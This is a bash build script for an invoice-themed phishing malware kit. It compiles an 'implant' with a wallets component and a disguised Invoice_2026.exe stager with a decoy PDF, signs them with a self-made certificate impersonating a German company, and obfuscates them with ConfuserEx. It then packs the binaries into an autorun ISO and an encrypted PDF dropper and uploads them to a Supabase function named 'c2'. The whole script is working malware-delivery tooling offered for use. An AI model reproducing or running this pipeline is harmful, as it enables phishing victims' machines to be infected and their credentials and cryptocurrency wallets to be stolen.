#!/usr/bin/env bash
# Builds the PDF dropper bundle and publishes it to Supabase.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT"

CONFIG="${CONFIG:-config.env}"
if [ ! -f "$CONFIG" ]; then
  echo "!! missing $CONFIG - run: cp config.env.example config.env" >&2
  exit 1
fi
# shellcheck disable=SC1090
set -a; . "$CONFIG"; set +a

: "${SUPABASE_URL:?SUPABASE_URL not set}"
: "${SUPABASE_KEY:?SUPABASE_KEY not set}"
: "${DROP_KEY:?DROP_KEY not set}"
: "${PDFPW:?PDFPW not set}"
: "${COMPANY:?COMPANY not set}"
OUT="${OUT:-Invoice_0412_signed.pdf}"

BASE="${SUPABASE_URL%/}/functions/v1/c2"

# Public landing page. Falls back to the Supabase /go route when unset.
GO_URL="${GO_URL:-}"
PAGE_KEY="${PAGE_KEY:-}"

need() { command -v "$1" >/dev/null 2>&1 || { echo "!! missing $1" >&2; exit 1; }; }
need python3; need openssl; need qpdf; need genisoimage; need curl

CSC="${CSC:-csc}"
command -v "$CSC" >/dev/null 2>&1 || { echo "!! no C# compiler (mono-devel)" >&2; exit 1; }

rm -rf build stage
mkdir -p build stage

echo "[1/10] config"
python3 - "$BASE" "$SUPABASE_KEY" "$DROP_KEY" <<'PY'
import sys
base, pub, key = sys.argv[1], sys.argv[2], sys.argv[3]
s = open("src/config.cs").read()
s = s.replace("@@BASE@@", base).replace("@@PUB@@", pub).replace("@@KEY@@", key)
open("build/config.cs", "w").write(s)
PY
grep -q '@@' build/config.cs && { echo "!! unsubstituted placeholder in config" >&2; exit 1; }

echo "[2/10] certificate"
if [ ! -f cert.pem ] || [ ! -f key.pem ]; then
  openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 730 -nodes \
    -subj "/C=DE/O=$COMPANY/CN=$COMPANY/emailAddress=buchhaltung@acme-industrial.de"
fi
openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem -passout "pass:$PDFPW" >/dev/null 2>&1 || true

echo "[3/10] sqlite"
if [ ! -f build/System.Data.SQLite.dll ]; then
  curl -fsSL -o build/sqlite.nupkg "https://www.nuget.org/api/v2/package/System.Data.SQLite.Core/1.0.119"
  mkdir -p build/sqlite
  unzip -oq build/sqlite.nupkg -d build/sqlite
  find build/sqlite -name System.Data.SQLite.dll -exec cp {} build/ \;
  find build/sqlite -path "*x64*" -name SQLite.Interop.dll -exec cp {} build/ \;
fi
[ -f build/System.Data.SQLite.dll ] || { echo "!! sqlite fetch failed" >&2; exit 1; }
[ -f build/SQLite.Interop.dll ] || { echo "!! interop fetch failed" >&2; exit 1; }

echo "[4/10] decoy"
python3 src/decoy.py build/decoy.pdf

echo "[5/10] compile"
REFS="/r:build/System.Data.SQLite.dll"
GZ="/r:System.IO.Compression.dll /r:System.IO.Compression.FileSystem.dll"

$CSC /nologo /optimize /target:exe $REFS $GZ \
  /out:build/implant.dll src/config.cs src/implant.cs src/wallets.cs
$CSC /nologo /optimize /target:exe $GZ /out:build/setup.exe src/config.cs src/setup.cs

ICON=""
[ -f app.ico ] && ICON="/win32icon:app.ico"

$CSC /nologo /optimize /target:winexe /r:System.Management.dll $GZ $ICON \
  /resource:build/decoy.pdf,decoy.pdf \
  /resource:build/SQLite.Interop.dll,interop.dll \
  /out:build/Invoice_2026.exe src/config.cs src/stager.cs

echo "[6/10] obfuscate"
if [ "${SKIP_CONFUSER:-0}" = "1" ]; then
  echo "    skipped"
elif command -v ConfuserEx.CLI.exe >/dev/null 2>&1; then
  ConfuserEx.CLI.exe -n src/build.crproj || echo "    !! confuser failed, continuing un-obfuscated"
else
  echo "    !! ConfuserEx.CLI.exe not on PATH, continuing un-obfuscated"
fi

echo "[7/10] sign"
if [ "${SKIP_SIGN:-0}" = "1" ]; then
  echo "    skipped"
else
  for f in build/Invoice_2026.exe build/setup.exe; do
    [ -f "$f" ] || continue
    osslsigncode sign -certs cert.pem -key key.pem -n "$COMPANY" \
      -i "https://acme-industrial.de" -h sha256 -ts "http://timestamp.digicert.com" \
      -in "$f" -out "$f.tmp" && mv "$f.tmp" "$f"
  done
fi

echo "[8/10] iso"
cp build/Invoice_2026.exe build/setup.exe build/System.Data.SQLite.dll stage/
cp build/decoy.pdf stage/Invoice_2026.pdf
printf '[autorun]\r\nshellexecute=Invoice_2026.exe\r\nlabel=INVOICE_0412\r\nicon=Invoice_2026.exe\r\n' > stage/autorun.inf
genisoimage -quiet -V "INVOICE_0412" -J -R -udf -o build/invoice.iso stage/

echo "[9/10] zip fallback"
python3 - <<'PY'
import zipfile
with zipfile.ZipFile("build/Invoice_2026.zip", "w", zipfile.ZIP_STORED) as z:
    z.write("build/invoice.iso", "Invoice_2026.iso")
    z.write("build/Invoice_2026.exe", "Invoice_2026.exe")
PY

echo "[10/10] pdf"
# Landing page: Render when configured, otherwise the Supabase /go route.
PDFLINK=""
if [ -n "$GO_URL" ]; then
  PDFLINK="${GO_URL%/}"
  [ -n "$PAGE_KEY" ] && PDFLINK="$PDFLINK?k=$PAGE_KEY"
else
  PDFLINK="$BASE/go?apikey=$SUPABASE_KEY"
fi

python3 src/pdf_dropper.py build/invoice.iso "Invoice_2026.iso" \
  "$PDFLINK" build/Invoice_2026.zip build/raw.pdf
qpdf --encrypt "" "$PDFPW" 256 --stream-data=compress -- build/raw.pdf build/enc.pdf
qpdf --certify build/enc.pdf -- "$OUT"

echo
echo "verify:"
if command -v pdfid.py >/dev/null 2>&1; then
  pdfid.py "$OUT" | grep -E "OpenAction|JavaScript|EmbeddedFiles|URI" || true
else
  strings "$OUT" | grep -cE "OpenAction|JavaScript|EmbeddedFiles" || true
fi
qpdf --show-encryption "$OUT" | head -3
ls -lh "$OUT" build/invoice.iso build/Invoice_2026.zip
sha256sum "$OUT" | tee build/SHA256SUMS

if [ "${NO_UPLOAD:-0}" = "1" ]; then
  echo; echo "upload skipped"; exit 0
fi

echo
echo "uploading to $BASE"
FAILED=0
up() {
  if curl -fsS -X POST "$BASE/up" \
      -H "apikey: $SUPABASE_KEY" -H "X-Drop-Key: $DROP_KEY" \
      -F "machine=build" -F "stage=$2" -F "file=@$1" >/dev/null; then
    echo "  ok   $1 -> $2"
  else
    echo "  FAIL $1 -> $2"
    FAILED=1
  fi
}
up build/invoice.iso invoice.bin
up build/Invoice_2026.zip invoice.zip
up build/implant.dll p.bin
up build/setup.exe setup.bin

if printf 'off=0\nhard=0\n' | curl -fsS -X POST "$BASE/up" \
    -H "apikey: $SUPABASE_KEY" -H "X-Drop-Key: $DROP_KEY" \
    -F "machine=build" -F "stage=cfg" -F "file=@-;filename=cfg" >/dev/null; then
  echo "  ok   cfg"
else
  echo "  FAIL cfg"
  FAILED=1
fi

if [ "$FAILED" = "1" ]; then
  echo
  echo "!! one or more uploads failed - check that verify_jwt is OFF on c2"
  exit 1
fi

echo
echo "  pdf  $OUT"
echo "  go   $PDFLINK"
